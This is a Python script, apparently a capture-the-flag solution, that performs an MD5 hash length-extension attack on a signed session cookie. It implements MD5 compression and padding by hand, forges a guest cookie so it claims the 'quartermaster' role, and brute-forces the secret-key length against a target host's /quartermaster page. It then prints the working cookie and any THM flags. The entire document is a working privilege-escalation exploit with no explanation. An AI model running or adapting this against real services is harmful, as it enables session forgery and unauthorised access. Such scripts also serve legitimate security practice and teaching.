import struct,base64,urllib.request,sys
# --- pure-python MD5 with resumable state ---
import math
S=[7,12,17,22]*4+[5,9,14,20]*4+[4,11,16,23]*4+[6,10,15,21]*4
K=[int(abs(math.sin(i+1))*2**32)&0xffffffff for i in range(64)]
def lrot(x,c): x&=0xffffffff; return ((x<<c)|(x>>(32-c)))&0xffffffff
def md5_compress(state,block):
    a,b,c,d=state
    M=struct.unpack('<16I',block)
    A,B,C,D=a,b,c,d
    for i in range(64):
        if i<16: F=(B&C)|(~B&D); g=i
        elif i<32: F=(D&B)|(~D&C); g=(5*i+1)%16
        elif i<48: F=B^C^D; g=(3*i+5)%16
        else: F=C^(B|(~D&0xffffffff)); g=(7*i)%16
        F=(F+A+K[i]+M[g])&0xffffffff
        A=D;D=C;C=B;B=(B+lrot(F,S[i]))&0xffffffff
    return [(a+A)&0xffffffff,(b+B)&0xffffffff,(c+C)&0xffffffff,(d+D)&0xffffffff]
def md5_pad(msglen):
    pad=b'\x80'+b'\x00'*((56-(msglen+1)%64)%64)+struct.pack('<Q',msglen*8)
    return pad
def md5_extend(orig_hex,orig_total_len,append):
    state=list(struct.unpack('<4I',bytes.fromhex(orig_hex)))
    # start from padded length
    newlen=orig_total_len+len(md5_pad(orig_total_len))
    data=append+md5_pad(newlen+len(append))
    for i in range(0,len(data),64):
        state=md5_compress(state,data[i:i+64])
    return struct.pack('<4I',*state).hex()

T="<TARGET_IP>"
orig=b"sid=66864e83e47a7de4696ea66edf25c6e1&user=guest&role=viewer"
sig="b5c24d01be6c770ae4319fa2f71e3a39"
append=b"&role=quartermaster"
def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
for klen in range(1,49):
    glue=md5_pad(klen+len(orig))
    forged=orig+glue+append
    newsig=md5_extend(sig,klen+len(orig),append)
    cookie=b64u(forged)+"."+newsig
    req=urllib.request.Request("http://%s:8080/quartermaster"%T,headers={"Cookie":"sess="+cookie})
    try:
        body=urllib.request.urlopen(req,timeout=8).read().decode(errors="replace")
    except Exception as e:
        body="ERR:%s"%e
    if "Access denied" not in body and ("permit" in body.lower() or "issue" in body.lower() or "THM{" in body or "quartermaster" in body.lower() and "denied" not in body.lower()):
        print("KLEN %d WORKS"%klen)
        print("COOKIE:",cookie)
        import re
        toks=re.findall(r"THM\{[^}]*\}",body); print("TOKENS:",toks)
        print(re.sub(r"\s+"," ",re.sub(r"<[^>]+>"," ",body))[:1200])
        break
    else:
        st="denied" if "Access denied" in body else body[:40]
        print("klen %d -> %s"%(klen,st))
